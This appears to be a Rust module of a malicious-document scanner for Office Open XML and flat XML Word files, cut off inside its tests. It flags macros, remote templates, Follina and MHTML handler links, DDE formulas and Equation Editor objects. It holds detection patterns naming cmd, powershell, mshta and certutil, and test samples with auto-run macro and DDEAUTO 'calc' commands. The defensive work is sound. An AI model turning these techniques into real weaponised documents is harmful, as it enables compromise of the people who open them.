//! Reads Office Open XML files: Word, Excel and PowerPoint documents since Office 2007 (docx,
//! xlsx, pptx and their macro-enabled and template kin).
//!
//! Such a file is a ZIP file of parts. Most parts are XML, and `.rels` parts say how the parts
//! relate to each other and to things outside the file. What makes a file a risk is in few
//! places: a VBA project, relationships that point outside, fields and links that start
//! programs, macro sheets, and embedded objects.

use crate::document::DocumentFeatures;
use crate::{ole, zip};
use regex::Regex;
use std::sync::OnceLock;

/// The most bytes that one part may have.
/// The most pictures of one file in which QR codes are looked for, and the largest of them.
const MOST_PICTURES: usize = 40;
const LARGEST_PICTURE: usize = 8 << 20;
const LARGEST_PART: usize = 32 << 20;
/// The most bytes of all parts that are read together.
const LARGEST_TOTAL: usize = 128 << 20;
/// How many part names are listed in the report.
const MOST_PARTS_LISTED: usize = 500;
/// The class identifier of the Equation Editor, as its bytes are in a file.
const EQUATION_EDITOR: [u8; 16] = [
    0x02, 0xce, 0x02, 0, 0, 0, 0, 0, 0xc0, 0, 0, 0, 0, 0, 0, 0x46,
];

/// Whether the entries of a ZIP file are those of an Office Open XML document.
pub fn is_document(entries: &[zip::Entry]) -> bool {
    // Office does not go by the case of a part name, and finds the parts through the
    // relationships, so the folders can have any name
    entries
        .iter()
        .any(|entry| entry.name.eq_ignore_ascii_case("[Content_Types].xml"))
        && entries.iter().any(|entry| {
            let lower = entry.name.to_ascii_lowercase();
            lower == "_rels/.rels"
                || ["word/", "xl/", "ppt/", "visio/"]
                    .iter()
                    .any(|folder| lower.starts_with(folder))
        })
}

/// What is said of a ZIP file that programs read in different ways.
pub const AMBIGUITY: &str = "The ZIP file can be read in two ways: its directory and its entries do not say the same. Programs that open it differ in which they go by, so one shows other files than another";

/// The address that marks an Office document in one XML file (Flat OPC), and the one of a
/// Word 2003 XML file.
const FLAT_PACKAGE: &str = "schemas.microsoft.com/office/2006/xmlpackage";
const WORD_2003: &str = "schemas.microsoft.com/office/word/2003/wordml";

/// Whether the bytes are an Office document that is kept as one XML file: a package with
/// its parts in it (Flat OPC), or a Word 2003 XML file. Word opens both whatever the file
/// is named, and both can hold macros.
pub fn is_flat(data: &[u8]) -> bool {
    let start = String::from_utf8_lossy(&data[..data.len().min(8192)]).to_ascii_lowercase();
    let start = start.trim_start_matches(['\u{feff}', ' ', '\t', '\r', '\n']);
    start.starts_with("<?xml") && (start.contains(FLAT_PACKAGE) || start.contains(WORD_2003))
}

/// The pieces of an XML text between the opening and closing tags with the given name, with
/// any prefix: for each the opening tag and what is inside.
fn elements<'a>(xml: &'a str, name: &str) -> Vec<(&'a str, &'a str)> {
    let pattern = pattern_for('e', name, |name| {
        format!(r"(?s)(<(?:[\w.-]+:)?{name}\b[^>]*>)(.*?)</(?:[\w.-]+:)?{name}>")
    });
    pattern
        .captures_iter(xml)
        .filter_map(|found| Some((found.get(1)?.as_str(), found.get(2)?.as_str())))
        .collect()
}

/// Looks at an Office document that is kept as one XML file.
pub fn examine_flat(data: &[u8], depth: usize) -> DocumentFeatures {
    let xml = String::from_utf8_lossy(data);
    let is_package = xml[..xml.len().min(8192)]
        .to_ascii_lowercase()
        .contains(FLAT_PACKAGE);
    if is_package {
        // The parts are put into a ZIP file and read as the parts of one are
        let mut files: Vec<(String, Vec<u8>)> = Vec::new();
        for (tag, inside) in elements(&xml, "part") {
            let Some(name) = attribute(tag, "name") else {
                continue;
            };
            let name = name.trim_start_matches('/').to_string();
            let binary = elements(inside, "binaryData").first().map(|found| found.1);
            let content = match binary {
                Some(text) => crate::mime::base64(text.as_bytes()),
                None => elements(inside, "xmlData")
                    .first()
                    .map_or(inside, |found| found.1)
                    .as_bytes()
                    .to_vec(),
            };
            files.push((name, content));
        }
        files.push(("[Content_Types].xml".to_string(), Vec::new()));
        let mut features = examine_inside(&zip::stored(&files), depth);
        features.description = features
            .description
            .replace("Office Open XML", "Office Open XML in one XML file");
        if features.has("vba_macros") {
            features.found(
                "macros_in_xml_document",
                "Macros are kept in an Office document that is one XML file, which Word opens and many scanners do not read",
                3,
                "Flat OPC",
            );
        }
        return features;
    }

    let mut features = DocumentFeatures {
        description: "Word 2003 XML document".to_string(),
        ..DocumentFeatures::default()
    };
    features.search(data);
    content(&mut features, "the document", &xml);
    for (tag, inside) in elements(&xml, "binData") {
        let name = attribute(tag, "name").unwrap_or_else(|| "data".to_string());
        let bytes = crate::mime::base64(inside.as_bytes());
        features.parts.push(name.clone());
        if bytes.starts_with(b"ActiveMime") {
            crate::mime::activemime(&mut features, &name, &bytes, depth);
            continue;
        }
        features.embed(&name, &bytes);
        features.search(&bytes);
        if let Some(inner) = ole::inside(&bytes, depth) {
            features.absorb(inner, &name);
        }
    }
    features
}

/// The pattern of one kind for a tag or attribute name. A pattern is made once and kept for
/// as long as the program runs: to make one takes far longer than to use it, and a workbook
/// asks for the same few names once for every cell. `kind` keeps the patterns of the three
/// callers apart.
fn pattern_for(kind: char, name: &str, make: fn(&str) -> String) -> &'static Regex {
    use std::collections::HashMap;
    use std::sync::{Mutex, OnceLock};
    static KEPT: OnceLock<Mutex<HashMap<(char, String), &'static Regex>>> = OnceLock::new();
    let kept = KEPT.get_or_init(|| Mutex::new(HashMap::new()));
    let mut kept = kept.lock().unwrap_or_else(|poisoned| poisoned.into_inner());
    // The names come from this program and not from the file, so they are few
    kept.entry((kind, name.to_string())).or_insert_with(|| {
        Box::leak(Box::new(
            Regex::new(&make(&regex::escape(name))).expect("a fixed pattern"),
        ))
    })
}

/// The value of an attribute in the text of an XML tag, with `&amp;` and its kin put back.
fn attribute(tag: &str, name: &str) -> Option<String> {
    let pattern = pattern_for('a', name, |name| {
        format!(r#"(?:^|[\s:]){name}\s*=\s*(?:"([^"]*)"|'([^']*)')"#)
    });
    let found = pattern.captures(tag)?;
    let value = found.get(1).or(found.get(2))?.as_str();
    Some(plain(value))
}

/// XML text as it is meant: with the five named characters put back.
fn plain(text: &str) -> String {
    text.replace("&lt;", "<")
        .replace("&gt;", ">")
        .replace("&quot;", "\"")
        .replace("&apos;", "'")
        .replace("&amp;", "&")
}

/// Text with `%20` and its kin put back.
fn percent_decoded(text: &str) -> String {
    let bytes = text.as_bytes();
    let mut plain = Vec::with_capacity(bytes.len());
    let mut at = 0;
    while at < bytes.len() {
        let code = (bytes[at] == b'%')
            .then(|| text.get(at + 1..at + 3))
            .flatten()
            .and_then(|digits| u8::from_str_radix(digits, 16).ok());
        match code {
            Some(byte) => {
                plain.push(byte);
                at += 3;
            }
            None => {
                plain.push(bytes[at]);
                at += 1;
            }
        }
    }
    String::from_utf8_lossy(&plain).into_owned()
}

/// The tags with the given name in XML text. The name is given without its prefix.
fn tags<'a>(xml: &'a str, name: &str) -> Vec<&'a str> {
    let pattern = pattern_for('t', name, |name| format!(r"<(?:\w+:)?{name}\b[^>]*>"));
    pattern.find_iter(xml).map(|found| found.as_str()).collect()
}

/// The text between the opening and closing tags with the given name, of all such tags, joined.
fn text_of(xml: &str, name: &str) -> String {
    let pattern = pattern_for('x', name, |name| {
        format!(r"(?s)<(?:\w+:)?{name}\b[^>]*>(.*?)</(?:\w+:)?{name}>")
    });
    pattern
        .captures_iter(xml)
        .map(|found| plain(&found[1]))
        .collect::<Vec<_>>()
        .join("")
}

/// Looks at one relationship that points outside the file.
fn outside(features: &mut DocumentFeatures, part: &str, kind: &str, target: &str) {
    let lower = target.to_ascii_lowercase();
    let evidence = format!("{part}: {target}");
    features.text.push_str(target);
    features.text.push('\n');

    if lower.contains("!x-usc:") || lower.starts_with("mhtml:") {
        features.found(
            "mhtml_link",
            "An object is loaded through the MHTML handler from an address, as the exploit of CVE-2021-40444 does",
            6,
            &evidence,
        );
    }
    if [
        "ms-msdt:",
        "ms-search:",
        "search-ms:",
        "ms-excel:",
        "ms-word:",
        "javascript:",
        "vbscript:",
    ]
    .iter()
    .any(|scheme| lower.contains(scheme))
    {
        features.found("handler_link", "A link starts a Windows handler, as the exploit of CVE-2022-30190 (Follina) does with ms-msdt", 6, &evidence);
    }
    let to_share = lower.starts_with("\\\\")
        || lower.starts_with("smb:")
        || (lower.starts_with("file://") && !lower.starts_with("file:///"));
    // A template or object on the reader's own disk is what Office writes itself: only one that
    // is fetched from elsewhere is a risk
    let fetched = to_share
        || ["http://", "https://", "ftp://", "mhtml:"]
            .iter()
            .any(|scheme| lower.starts_with(scheme));
    let kind = match kind {
        "attachedTemplate" | "frame" | "subDocument" | "aFChunk" if !fetched => "",
        "oleObject" if !fetched => "linked file",
        kind => kind,
    };
    match kind {
        "attachedTemplate" => features.found(
            "remote_template",
            "The template is loaded from outside the file when it is opened, which can bring macros with it",
            6,
            &evidence,
        ),
        "oleObject" => {
            features.found("external_object", "An OLE object is loaded from outside the file when it is opened", 6, &evidence)
        }
        "linked file" => features.found("linked_object", "An object is linked to a file outside the document", 2, &evidence),
        "frame" | "subDocument" | "aFChunk" => features.found("external_content", "Content is loaded from outside the file", 4, &evidence),
        "externalLink" | "externalLinkPath" | "xlExternalLinkPath/xlPathMissing" => {
            features.found("external_workbook", "A link to another workbook", 1, &evidence)
        }
        "image" | "video" | "audio" | "media" if to_share => features.found(
            "share_link",
            "A picture or media file is loaded from a file share, which sends the reader's Windows login to that server",
            5,
            &evidence,
        ),
        "image" | "video" | "audio" | "media" => {
            features.found("external_media", "A picture or media file is loaded from an address, which tells the sender that the file was opened", 2, &evidence)
        }
        "hyperlink" if to_share => features.found("share_link_in_text", "A link in the text points to a file share", 2, &evidence),
        _ => {}
    }
}

/// Looks at a `.rels` part: the relationships of one part.
fn relationships(features: &mut DocumentFeatures, part: &str, xml: &str) {
    for tag in tags(xml, "Relationship") {
        let kind = attribute(tag, "Type").unwrap_or_default();
        let kind = kind
            .rsplit("/relationships/")
            .next()
            .unwrap_or(&kind)
            .to_string();
        let target = attribute(tag, "Target").unwrap_or_default();
        let is_outside =
            attribute(tag, "TargetMode").is_some_and(|mode| mode.eq_ignore_ascii_case("external"));
        if is_outside {
            outside(features, part, &kind, &target);
        } else if kind == "aFChunk" {
            features.found(
                "imported_chunk",
                "Another document is brought into the text when the file is opened",
                2,
                &format!("{part}: {target}"),
            );
        }
    }
}

/// Looks at the XML of a part that is not a `.rels` part.
fn content(features: &mut DocumentFeatures, name: &str, xml: &str) {
    let lower_name = name.to_ascii_lowercase();

    // Field instructions in Word: the text of w:instrText pieces, and the instr of w:fldSimple
    let mut instructions = vec![text_of(xml, "instrText")];
    instructions.extend(
        tags(xml, "fldSimple")
            .iter()
            .filter_map(|tag| attribute(tag, "instr")),
    );
    for instruction in instructions {
        features.field(name, &instruction);
    }

    // DDE links in Excel
    for tag in tags(xml, "ddeLink") {
        let service = attribute(tag, "ddeService").unwrap_or_default();
        let topic = attribute(tag, "ddeTopic").unwrap_or_default();
        features.found(
            "dde_link",
            "A DDE link, which can start a program when the file is opened",
            6,
            &format!("{name}: {service}|{topic}"),
        );
    }
    // A formula that calls a program through DDE: =cmd|'/c calc'!A1
    let formula = Regex::new(r"(?i)[=+\-@]\s*(cmd|msexcel|powershell|mshta|rundll32|regsvr32|wscript|cscript|certutil)\s*\|[^<]{0,150}").expect("a fixed pattern");
    for found in formula.find_iter(xml) {
        features.found(
            "dde_formula",
            "A formula starts a program through DDE",
            6,
            &format!("{name}: {}", plain(found.as_str())),
        );
    }

    if lower_name == "xl/workbook.xml" {
        for tag in tags(xml, "definedName") {
            let defined = attribute(tag, "name")
                .unwrap_or_default()
                .to_ascii_lowercase();
            if [
                "auto_open",
                "auto_close",
                "auto_activate",
                "auto_deactivate",
            ]
            .iter()
            .any(|auto| defined.contains(auto))
            {
                features.found(
                    "auto_start_name",
                    "A defined name runs a macro when the workbook is opened or closed",
                    4,
                    &defined,
                );
            }
        }
        for tag in tags(xml, "sheet") {
            let state = attribute(tag, "state").unwrap_or_default();
            if state == "veryHidden" || state == "hidden" {
                let sheet = attribute(tag, "name").unwrap_or_default();
                features.found(
                    "hidden_sheet",
                    "A sheet is hidden",
                    1,
                    &format!("{sheet} ({state})"),
                );
            }
        }
    }
    if lower_name.starts_with("customui/") {
        for tag in tags(xml, "customUI") {
            if let Some(macro_name) = attribute(tag, "onLoad") {
                features.found(
                    "ribbon_auto_start",
                    "The ribbon of the file runs a macro when it is loaded",
                    1,
                    &format!("{name}: {macro_name}"),
                );
            }
        }
    }

    // What the document says about itself
    let named: &[(&str, &str)] = match lower_name.as_str() {
        "docprops/core.xml" => &[
            ("creator", "author"),
            ("lastModifiedBy", "last_modified_by"),
            ("created", "created"),
            ("modified", "modified"),
            ("title", "title"),
            ("subject", "subject"),
            ("revision", "revision"),
        ],
        "docprops/app.xml" => &[
            ("Application", "application"),
            ("AppVersion", "application_version"),
            ("Company", "company"),
            ("Manager", "manager"),
            ("Template", "template"),
        ],
        _ => &[],
    };
    for (tag, property) in named {
        features.property(property, &text_of(xml, tag));
    }

    // The text in which URLs are searched: without the names of the XML vocabularies, which are
    // written as addresses in every part
    let without_names = Regex::new(r#"\sxmlns(:\w+)?\s*=\s*("[^"]*"|'[^']*')"#)
        .expect("a fixed pattern")
        .replace_all(xml, " ");
    let without_names =
        Regex::new(r#"\s(\w+:)?(schemaLocation|Ignorable|uri)\s*=\s*("[^"]*"|'[^']*')"#)
            .expect("a fixed pattern")
            .replace_all(&without_names, " ");
    features.text.push_str(&plain(&without_names));
    features.text.push('\n');
}

/// What the names of the parts say the document is.
fn description(names: &[String], types: &str) -> String {
    let application = if names.iter().any(|name| name.starts_with("word/")) {
        "Word document"
    } else if names.iter().any(|name| name.starts_with("xl/")) {
        "Excel workbook"
    } else if names.iter().any(|name| name.starts_with("ppt/")) {
        "PowerPoint presentation"
    } else {
        "Office document"
    };
    let lower = types.to_ascii_lowercase();
    let mut said = Vec::new();
    if names.iter().any(|name| name == "xl/workbook.bin") {
        said.push("binary");
    }
    if lower.contains("macroenabled") {
        said.push("macro-enabled");
    }
    if lower.contains("template") {
        said.push("template");
    }
    if lower.contains("addin") {
        said.push("add-in");
    }
    match said.is_empty() {
        true => format!("{application} (Office Open XML)"),
        false => format!("{application} (Office Open XML, {})", said.join(", ")),
    }
}

/// Looks at an Office Open XML file.
pub fn examine(data: &[u8]) -> DocumentFeatures {
    if is_flat(data) {
        return examine_flat(data, 0);
    }
    let mut features = examine_inside(data, 0);
    if !data.starts_with(b"PK\x03\x04") {
        features.found(
            "archive_ambiguity",
            AMBIGUITY,
            3,
            "the file does not start as a ZIP file starts",
        );
    }
    features
}

/// Looks at an Office Open XML file that is `depth` documents deep inside another.
pub fn examine_inside(data: &[u8], depth: usize) -> DocumentFeatures {
    let mut features = DocumentFeatures::default();
    let entries = zip::entries(data);
    for odd in zip::oddities(data).iter().take(8) {
        features.found("archive_ambiguity", AMBIGUITY, 3, odd);
    }
    let names: Vec<String> = entries.iter().map(|entry| entry.name.clone()).collect();
    features.parts = names.iter().take(MOST_PARTS_LISTED).cloned().collect();
    if names.len() > MOST_PARTS_LISTED {
        features.analysis_notes.push(format!(
            "the file has {} parts: the first {MOST_PARTS_LISTED} are listed",
            names.len()
        ));
    }

    let mut types = String::new();
    let mut read_total = 0;
    // The actions of the shapes of a presentation, and where the relationships of its parts
    // point: an action names its program through a relationship
    let mut actions: Vec<(String, String, String, bool)> = Vec::new();
    let mut targets: std::collections::HashMap<(String, String), String> =
        std::collections::HashMap::new();
    // The cells of the sheets of a workbook, to work out what its macros build
    let mut book = crate::cells::Book::default();
    let mut pictures = 0;
    for entry in &entries {
        let name = entry.name.as_str();
        let lower = name.to_ascii_lowercase();
        let ending = lower.rsplit('.').next().unwrap_or("");

        // What a part is, is told from its name before it is read
        if lower.contains("/macrosheets/") {
            features.found("excel4_macros", "The workbook has Excel 4.0 macro sheets, an old kind of macro that scanners often miss", 5, name);
        }
        if lower.contains("/activex/") && ending == "bin" {
            features.found("activex_control", "An ActiveX control is embedded", 3, name);
        }
        let is_macros = lower.ends_with("vbaproject.bin");
        let is_embedded = lower.contains("/embeddings/")
            || lower.ends_with("oleobject.bin")
            || lower.contains("/activex/") && ending == "bin";
        let is_markup = matches!(ending, "xml" | "rels" | "vml");
        let is_records = !is_embedded && !is_macros && crate::xlsb::is_part(&lower);
        let is_other = !is_markup
            && !is_embedded
            && !is_macros
            && !is_records
            && !matches!(
                ending,
                "rtf" | "htm" | "html" | "mht" | "exe" | "dll" | "js" | "vbs" | "hta"
            );
        // A part that is named as a picture, or as nothing in particular, and starts as an
        // OLE file or a program does: the macros of a document are found by Office through
        // the relationships, whatever their part is named
        let is_disguised = is_other
            && zip::start(data, entry, 8).is_some_and(|start| {
                start.starts_with(&crate::cfb::MAGIC) || start.starts_with(b"MZ")
            });
        if is_disguised {
            features.found(
                "disguised_part",
                "A part is named as a picture or as other data, and is an OLE file or a program",
                3,
                name,
            );
        }
        if is_other && !is_disguised {
            // Pictures, fonts and the like are not read, but a QR code in a picture is
            let is_picture = matches!(ending, "png" | "jpg" | "jpeg" | "gif" | "bmp");
            if is_picture && pictures < MOST_PICTURES && read_total < LARGEST_TOTAL {
                if let Ok(bytes) = zip::read(data, entry, LARGEST_PICTURE) {
                    pictures += 1;
                    read_total += bytes.len();
                    crate::qr::note_picture(&mut features, name, &bytes);
                }
            }
            continue;
        }
        if read_total >= LARGEST_TOTAL {
            features
                .analysis_notes
                .push(format!("{name} was not read: the size limit is reached"));
            continue;
        }
        let bytes = match zip::read(data, entry, LARGEST_PART) {
            Ok(bytes) => bytes,
            Err(error) => {
                features.analysis_notes.push(error);
                continue;
            }
        };
        read_total += bytes.len();

        if is_macros {
            // The project is an OLE file: its macros are read
            let project = ole::inside(&bytes, depth)
                .filter(|inner| inner.has("vba_macros") || inner.has("empty_vba_project"));
            match project {
                Some(inner) => features.absorb(inner, name),
                None => {
                    features.found("vba_macros", "The file holds VBA macros", 5, name);
                    features.analysis_notes.push(format!(
                        "{name}: the source of the macros could not be read"
                    ));
                }
            }
            features.embed(name, &bytes);
        } else if is_records {
            crate::xlsb::part(&mut features, &mut book, name, &bytes);
        } else if is_markup {
            let xml = String::from_utf8_lossy(&bytes);
            if name.eq_ignore_ascii_case("[Content_Types].xml") {
                types = xml.to_string();
            } else if ending == "rels" {
                relationships(&mut features, name, &xml);
                if lower.starts_with("ppt/") {
                    for tag in tags(&xml, "Relationship") {
                        if let (Some(id), Some(target)) =
                            (attribute(tag, "Id"), attribute(tag, "Target"))
                        {
                            targets.insert((name.to_string(), id), target);
                        }
                    }
                }
                if lower.starts_with("xl/_rels/workbook.") {
                    for tag in tags(&xml, "Relationship") {
                        if let (Some(id), Some(part)) =
                            (attribute(tag, "Id"), attribute(tag, "Target"))
                        {
                            book.relate(&id, &part);
                        }
                    }
                }
            } else {
                content(&mut features, name, &xml);
                workbook_cells(&mut features, &mut book, name, &xml);
                if lower.starts_with("ppt/") {
                    for (tag_name, over) in [("hlinkClick", false), ("hlinkMouseOver", true)] {
                        for tag in tags(&xml, tag_name) {
                            if let Some(action) = attribute(tag, "action") {
                                let id = attribute(tag, "id").unwrap_or_default();
                                actions.push((name.to_string(), id, action, over));
                            }
                        }
                    }
                }
            }
        } else {
            if is_embedded && !lower.contains("/activex/") {
                features.found("embedded_object", "An object or file is embedded", 1, name);
            }
            if bytes
                .windows(EQUATION_EDITOR.len())
                .any(|window| window == EQUATION_EDITOR)
            {
                features.found(
                    "equation_editor",
                    "An Equation Editor object, which the exploits of CVE-2017-11882 and CVE-2018-0802 use",
                    9,
                    name,
                );
            }
            features.embed(name, &bytes);
            features.search(&bytes);
            // A document inside the document is looked into
            if let Some(inner) = ole::inside(&bytes, depth) {
                features.absorb(inner, name);
            }
        }
    }
    for (part, id, action, over) in actions {
        let lower = action.to_ascii_lowercase();
        let (folder, file) = part.rsplit_once('/').unwrap_or(("", &part));
        let target = targets
            .get(&(format!("{folder}/_rels/{file}.rels"), id))
            .map(|target| percent_decoded(target))
            .unwrap_or_default();
        let when = match over {
            true => "when the mouse moves over a shape",
            false => "on a click",
        };
        if lower.starts_with("ppaction://program") {
            features.found(
                "ppt_runs_program",
                "A shape of a presentation starts a program when it is clicked or when the mouse moves over it",
                6,
                &format!("{part}: {when}: {target}"),
            );
            features.text.push_str(&target);
            features.text.push('\n');
        } else if lower.starts_with("ppaction://macro") {
            features.found(
                "ppt_runs_macro",
                "A shape of a presentation runs a macro when it is clicked or when the mouse moves over it",
                match over {
                    true => 3,
                    false => 1,
                },
                &format!("{part}: {when}: {action}"),
            );
        } else if lower.starts_with("ppaction://ole") && over {
            features.found(
                "ppt_opens_object",
                "An embedded object of a presentation is opened when the mouse moves over a shape",
                3,
                &format!("{part}: {action}"),
            );
        }
    }
    book.finish(&mut features);
    features.description = description(&names, &types);
    features
}

/// Adds what an XML part of a workbook says about its cells to `book`: the sheets and the
/// names of the workbook, the texts that cells share, and the cells of a sheet. The
/// formulas of an Excel 4.0 macro sheet are noted, each with the cell it is in.
fn workbook_cells(
    features: &mut DocumentFeatures,
    book: &mut crate::cells::Book,
    name: &str,
    xml: &str,
) {
    use crate::xlm::Value;
    static PATTERNS: OnceLock<[Regex; 5]> = OnceLock::new();
    let [cells, formula, value, shared, defined] = PATTERNS.get_or_init(|| {
        [
            r"(?s)<c\s([^>]*?)(?:/>|>(.*?)</c>)",
            r"(?s)<f\b[^>]*>(.*?)</f>",
            r"(?s)<v\b[^>]*>(.*?)</v>",
            r"(?s)<si\b[^>]*>(.*?)</si>",
            r"(?s)<definedName\b([^>]*)>(.*?)</definedName>",
        ]
        .map(|pattern| Regex::new(pattern).expect("a fixed pattern"))
    });
    // The value of an attribute, in a tag that a program wrote
    let said = |tag: &str, name: &str| -> Option<String> {
        let opening = format!("{name}=\"");
        tag.match_indices(&opening)
            .find(|(at, _)| {
                tag[..*at]
                    .chars()
                    .next_back()
                    .is_none_or(char::is_whitespace)
            })
            .and_then(|(at, _)| {
                let start = at + opening.len();
                Some(tag[start..start + tag[start..].find('"')?].to_string())
            })
    };
    let lower = name.to_ascii_lowercase();
    if lower == "xl/workbook.xml" {
        for tag in tags(xml, "sheet") {
            if let (Some(sheet), Some(id)) = (attribute(tag, "name"), attribute(tag, "id")) {
                book.list(&sheet, &id);
            }
        }
        for found in defined.captures_iter(xml) {
            let defined = attribute(&found[1], "name").unwrap_or_default();
            book.name(&defined, crate::xlm::parse(&plain(&found[2]), None));
        }
    } else if lower == "xl/sharedstrings.xml" {
        for found in shared.captures_iter(xml) {
            book.text(text_of(&found[1], "t"));
        }
    }
    let is_macro = lower.contains("/macrosheets/");
    if !is_macro && !lower.starts_with("xl/worksheets/") {
        return;
    }
    let page = book.sheet(name, "", is_macro, false);
    for cell in cells.captures_iter(xml) {
        let Some(at) = said(&cell[1], "r") else {
            continue;
        };
        let Some((row, column)) = crate::xlm::cell_at(&at, None) else {
            continue;
        };
        let place = (page, row, column);
        let inside = cell.get(2).map_or("", |inside| inside.as_str());
        let kind = said(&cell[1], "t").unwrap_or_default();
        let held = value.captures(inside).map(|found| plain(&found[1]));
        match (kind.as_str(), held) {
            ("s", Some(number)) => {
                if let Ok(number) = number.trim().parse() {
                    book.shares(place, number);
                }
            }
            ("inlineStr", _) => book.value(place, Value::Text(text_of(inside, "t"))),
            ("str", Some(text)) => book.value(place, Value::Text(text)),
            ("b", Some(text)) => book.value(place, Value::Bool(text.trim() == "1")),
            ("" | "n", Some(text)) => {
                if let Ok(number) = text.trim().parse() {
                    book.value(place, Value::Number(number));
                }
            }
            _ => {}
        }
        if is_macro {
            if let Some(found) = formula.captures(inside) {
                let label = format!("{name} {at}");
                if let Some(formula) = crate::xlm::text_formula(features, &label, &plain(&found[1]))
                {
                    book.formula(place, formula);
                }
            }
        }
    }
}

#[cfg(test)]
pub mod samples {
    //! Office Open XML files for tests.
    use crate::zip::samples::zip;

    pub const TYPES: &str = r#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>"#;
    pub const NAMES: &str = r#"xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships""#;

    /// A Word document with the given text of its body, and further parts.
    pub fn word(body: &str, parts: &[(&str, &[u8])]) -> Vec<u8> {
        let document = format!(
            r#"<?xml version="1.0"?><w:document {NAMES}><w:body>{body}</w:body></w:document>"#
        );
        let mut files: Vec<(&str, &[u8])> = vec![
            ("[Content_Types].xml", TYPES.as_bytes()),
            ("word/document.xml", document.as_bytes()),
        ];
        files.extend(parts);
        zip(&files, true)
    }

    /// A workbook with the given parts.
    pub fn excel(parts: &[(&str, &[u8])]) -> Vec<u8> {
        let mut files: Vec<(&str, &[u8])> = vec![("[Content_Types].xml", TYPES.as_bytes())];
        files.extend(parts);
        zip(&files, true)
    }

    /// A `.rels` part with one relationship.
    pub fn relationship(kind: &str, target: &str, outside: bool) -> Vec<u8> {
        let mode = if outside {
            r#" TargetMode="External""#
        } else {
            ""
        };
        format!(
            r#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/{kind}" Target="{target}"{mode}/></Relationships>"#
        )
        .into_bytes()
    }
}

#[cfg(test)]
mod tests {
    use super::samples::*;
    use super::*;

    fn ids(features: &DocumentFeatures) -> Vec<&str> {
        features
            .indicators
            .iter()
            .map(|indicator| indicator.id.as_str())
            .collect()
    }

    #[test]
    fn a_plain_document_has_no_indicators_and_no_vocabulary_addresses() {
        let data = word(
            "<w:p><w:r><w:t>See http://example.test/page for more.</w:t></w:r></w:p>",
            &[],
        );
        assert!(is_document(&zip::entries(&data)));
        let features = examine(&data);
        assert_eq!(ids(&features), Vec::<&str>::new());
        assert_eq!(features.description, "Word document (Office Open XML)");
        assert_eq!(features.parts, ["[Content_Types].xml", "word/document.xml"]);
        assert!(features.text.contains("http://example.test/page"));
        assert!(
            !features.text.contains("schemas.openxmlformats.org"),
            "{}",
            features.text
        );
    }

    #[test]
    fn a_zip_file_that_is_no_document_is_told_apart() {
        let data = crate::zip::samples::zip(&[("readme.txt", b"hello"), ("word.txt", b"x")], false);
        assert!(!is_document(&zip::entries(&data)));
    }

    #[test]
    fn macros_are_found() {
        let types = TYPES.replace(
            "wordprocessingml.document.main",
            "ms-word.document.macroEnabled.main",
        );
        let data = crate::zip::samples::zip(
            &[
                ("[Content_Types].xml", types.as_bytes()),
                ("word/document.xml", b"<w:document/>"),
                (
                    "word/vbaProject.bin",
                    b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1 project",
                ),
            ],
            true,
        );
        let features = examine(&data);
        assert_eq!(ids(&features), ["vba_macros"]);
        assert_eq!(
            features.description,
            "Word document (Office Open XML, macro-enabled)"
        );
        assert_eq!(
            (
                features.embedded[0].name.as_str(),
                features.embedded[0].kind.as_str()
            ),
            ("word/vbaProject.bin", "OLE file")
        );
    }

    #[test]
    fn macros_are_found_wherever_they_are_kept() {
        let source =
            "Attribute VB_Name = \"Module1\"\r\nSub AutoOpen()\r\n  Shell \"calc\"\r\nEnd Sub\r\n";
        let project = crate::vba::samples::project_file(&[("Module1", source)]);
        let types = TYPES.replace(
            "wordprocessingml.document.main",
            "ms-word.document.macroEnabled.main",
        );
        let with_part = |name: &str, types_name: &str| {
            crate::zip::samples::zip(
                &[
                    (types_name, types.as_bytes()),
                    ("_rels/.rels", b"<Relationships/>"),
                    ("w/d.xml", b"<w:document/>"),
                    (name, &project),
                ],
                true,
            )
        };
        let plain = examine(&with_part("word/vbaProject.bin", "[Content_Types].xml"));
        assert!(plain.has("auto_run_macro") && !plain.has("disguised_part"));

        // The part of the macros has another name, which Office finds through the
        // relationships, the folders have other names, and the list of types is in small letters
        for name in ["word/media/image1.png", "w/v.bin", "WORD/VBAPROJECT.BIN"] {
            let data = with_part(name, "[content_types].xml");
            assert!(is_document(&zip::entries(&data)), "{name}");
            let features = examine(&data);
            assert!(features.has("auto_run_macro"), "{name}");
            assert_eq!(
                features.has("disguised_part"),
                !name.ends_with("BIN"),
                "{name}"
            );
        }

        // Bytes before the ZIP file
        let mut data = vec![0u8; 300];
        data.extend(with_part("word/vbaProject.bin", "[Content_Types].xml"));
        let features = examine(&data);
        assert!(features.has("auto_run_macro"));
        assert_eq!(
            features.indicators[0].evidence,
            [
                "the directory gives places that are 300 bytes off",
                "the file does not start as a ZIP file starts"
            ]
        );
    }

    /// Bytes as base64, in one line.
    fn to_base64(bytes: &[u8]) -> String {
        const LETTERS: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut text = String::new();
        for three in bytes.chunks(3) {
            let bits = (three[0] as u32) << 16
                | (*three.get(1).unwrap_or(&0) as u32) << 8
                | *three.get(2).unwrap_or(&0) as u32;
            for place in 0..4 {
                text.push(match place <= three.len() {
                    true => LETTERS[(bits >> (18 - 6 * place) & 63) as usize] as char,
                    false => '=',
                });
            }
        }
        text
    }

    #[test]
    fn a_document_in_one_xml_file_is_read() {
        let source =
            "Attribute VB_Name = \"Module1\"\r\nSub AutoOpen()\r\n  Shell \"calc\"\r\nEnd Sub\r\n";
        let project = crate::vba::samples::project_file(&[("Module1", source)]);

        // The parts of a document in one file, with another prefix than the usual one
        let flat = format!(
            "<?xml version=\"1.0\"?><?mso-application progid=\"Word.Document\"?><p:package xmlns:p=\"http://schemas.microsoft.com/office/2006/xmlPackage\"><p:part p:name=\"/word/document.xml\"><p:xmlData><w:document><w:instrText>DDEAUTO cmd.exe /c calc</w:instrText></w:document></p:xmlData></p:part><p:part p:name=\"/word/vbaProject.bin\"><p:binaryData>{}</p:binaryData></p:part></p:package>",
            to_base64(&project)
